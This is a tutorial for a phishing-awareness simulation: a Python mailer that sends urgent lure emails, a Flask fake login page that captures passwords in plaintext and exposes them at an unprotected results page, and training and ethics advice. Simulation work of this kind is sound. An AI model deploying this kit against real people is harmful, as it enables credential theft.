# phishing-email-simulation
Part 1: The Phishing Email Generator (Python)
This script uses Python to generate emails with varying urgency and topics. We use the yagmail library (for Gmail) or smtplib for general sending.

Prerequisites:
bash
pip install yagmail
phishing_generator.py
source code:
import random
import yagmail  # Or use smtplib
import datetime

# Configuration
SENDER_EMAIL = "your-email@gmail.com"
SENDER_PASSWORD = "your-app-password" # Use an App Password if using 2FA

# Phishing Templates
# {target_name}, {company}, {link}, {date}
templates = [
    {
        "subject": "Urgent: Password Expiry for {company} Account",
        "body": """
        Hi {target_name},
        
        Your password for {company} will expire in 24 hours. To avoid service interruption, 
        please update your credentials immediately via the secure portal below.
        
        Update Password: {link}
        
        Regards,
        IT Support Team
        """
    },
    {
        "subject": "Invoice Overdue - Action Required",
        "body": """
        Hello {target_name},
        
        We have an unpaid invoice of $1,450.00 pending for your account. 
        Please review the document and settle payment to avoid late fees.
        
        View Invoice: {link}
        
        Accounting Department
        """
    },
    {
        "subject": "Scheduled Maintenance - {company}",
        "body": """
        Dear {target_name},
        
        We will be performing server maintenance on {date}. You must verify your 
        current session to ensure your data is backed up before we begin.
        
        Verify Session: {link}
        
        System Admin
        """
    }
]

def generate_phishing_email(target_name, target_email, company_name, tracking_link):
    """Selects a random template and fills in the details."""
    template = random.choice(templates)
    today = datetime.date.today().strftime("%B %d, %Y")
    
    subject = template["subject"].format(
        company=company_name
    )
    
    body = template["body"].format(
        target_name=target_name,
        company=company_name,
        link=tracking_link,
        date=today
    )
    
    return subject, body

def send_simulation_email(target_name, target_email, company_name, tracking_url):
    try:
        subject, body = generate_phishing_email(target_name, target_email, company_name, tracking_url)
        
        # Initialize yagmail client
        yag = yagmail.SMTP(SENDER_EMAIL, SENDER_PASSWORD)
        
        # Send email
        yag.send(to=target_email, subject=subject, contents=body)
        print(f"[+] Simulation email sent to: {target_email}")
        print(f"    Template Used: {subject}")
        
    except Exception as e:
        print(f"[-] Failed to send email to {target_email}: {e}")

# --- Example Usage ---
if __name__ == "__main__":
    # In a real scenario, load these from a CSV file
    victims = [
        {"name": "Alice Smith", "email": "alice@example.com"},
        {"name": "Bob Jones", "email": "bob@example.com"}
    ]
    
    # The URL where your Flask tracker is hosted
    tracker_url = "http://your-server-ip:5000/login"
    
    for victim in victims:
        send_simulation_email(victim['name'], victim['email'], "CorpNet", tracker_url)



        Part 2: The Tracking Server & Landing Page (Flask)
This part acts as the malicious server. When a user clicks the link in the email, they land here. If they type their password, it is captured and logged.

Prerequisites:
bash
pip install flask
tracker_server.py

souce code:
from flask import Flask, request, render_template_string, redirect
import datetime

app = Flask(__name__)

# Storage for simulated data (In production, use a database)
attack_log = []

# HTML Template for the Fake Login Page
# This mimics a generic corporate login
LOGIN_HTML = """
<!DOCTYPE html>
<html>
<head>
    <title>Secure Login - CorpNet</title>
    <style>
        body { font-family: Arial, sans-serif; background-color: #f0f2f5; display: flex; justify-content: center; align-items: center; height: 100vh; }
        .card { background: white; padding: 40px; border-radius: 8px; box-shadow: 0 4px 8px rgba(0,0,0,0.1); width: 350px; }
        h2 { text-align: center; color: #333; }
        input { width: 100%; padding: 10px; margin: 10px 0; border: 1px solid #ddd; border-radius: 4px; box-sizing: border-box; }
        button { width: 100%; padding: 10px; background-color: #007bff; color: white; border: none; border-radius: 4px; cursor: pointer; }
        button:hover { background-color: #0056b3; }
        .logo { text-align: center; font-weight: bold; font-size: 24px; margin-bottom: 20px; color: #007bff; }
    </style>
</head>
<body>
    <div class="card">
        <div class="logo">CorpNet</div>
        <h2>Sign In</h2>
        <form method="POST">
            <input type="text" name="username" placeholder="Username or Email" required>
            <input type="password" name="password" placeholder="Password" required>
            <button type="submit">Login</button>
        </form>
    </div>
</body>
</html>
"""

SUCCESS_REDIRECT = "https://www.google.com" # Redirect to a safe site after "phishing"

@app.route('/login')
def phishing_page():
    # Log that the user visited the link
    user_ip = request.remote_addr
    user_agent = request.headers.get('User-Agent')
    log_entry = {
        "timestamp": datetime.datetime.now().isoformat(),
        "ip": user_ip,
        "event": "LINK_CLICKED",
        "user_agent": user_agent
    }
    attack_log.append(log_entry)
    print(f"[!] User clicked link from IP: {user_ip}")
    return render_template_string(LOGIN_HTML)

@app.route('/login', methods=['POST'])
def capture_credentials():
    username = request.form.get('username')
    password = request.form.get('password')
    user_ip = request.remote_addr
    
    # Log the credentials (Vulnerability Identified!)
    log_entry = {
        "timestamp": datetime.datetime.now().isoformat(),
        "ip": user_ip,
        "event": "CREDENTIALS_ENTERED",
        "username": username,
        "password": password # Simulated capture
    }
    attack_log.append(log_entry)
    print(f"[!!!] CREDENTIALS CAPTURED from {user_ip}: {username} / {password}")
    
    # Redirect to education page or actual site
    return redirect(SUCCESS_REDIRECT)

@app.route('/admin/results')
def view_results():
    # Simple view of the simulation data
    return "<pre>" + "\n".join(str(log) for log in attack_log) + "</pre>"

if __name__ == '__main__':
    # Run on host 0.0.0.0 to make it accessible from the network
    app.run(host='0.0.0.0', port=5000, debug=True)




    Part 3: Learning Outcomes & Analysis Strategy
Once the simulation is run, you analyze the data collected in attack_log.

1. Identifying Vulnerabilities in Awareness
Click Rate: Compare the number of emails sent vs. the number of hits on /login. A high click rate indicates users are not inspecting URLs or sender addresses.
Submission Rate: Compare link clicks vs. POST requests (credentials entered). A high submission rate indicates users are not looking for HTTPS indicators or noticing subtle design flaws in the fake page.
2. Recognizing Suspicious Patterns (The "Teach-Back" Phase)
After the simulation, you must hold a debriefing session. Show the users the email they received and highlight:

The Sender Address: Explain that while the Display Name said "IT Support," the actual address was your-email@gmail.com.
The URL: Show them how to hover over a link to see the destination.
Urgency: Discuss how the email used fear ("Password will expire") to bypass critical thinking.
Generic Greetings: Explain that legitimate corporate IT usually addresses you by name, not "Valued Customer."
3. Strategies for Prevention
Based on the data, propose these measures:

Technical Controls: Implement SPF, DKIM, and DMARC records to prevent attackers from spoofing your domain in the first place.
Multi-Factor Authentication (MFA): Even if a user gave up their password in your simulation, MFA would have stopped the attacker from logging in.
Reporting Buttons: Install a "Report Phishing" button in the email client so users can easily alert security teams.
Ethical and Safety Guidelines
Before running this code, ensure you adhere to the following:

Authorization: Only send simulation emails to peers or employees who have agreed to participate in the security awareness training.
Isolation: Do not send this from your primary corporate email account, as it might trigger spam filters and blacklist your domain. Use a dedicated test account.
Data Privacy: If you capture credentials (even test ones), hash them or delete them immediately after the simulation. Do not store real passwords in plain text.
Debriefing: Always reveal the simulation immediately after a user interacts with the page. Do not let them believe their actual account has been compromised for an extended period.
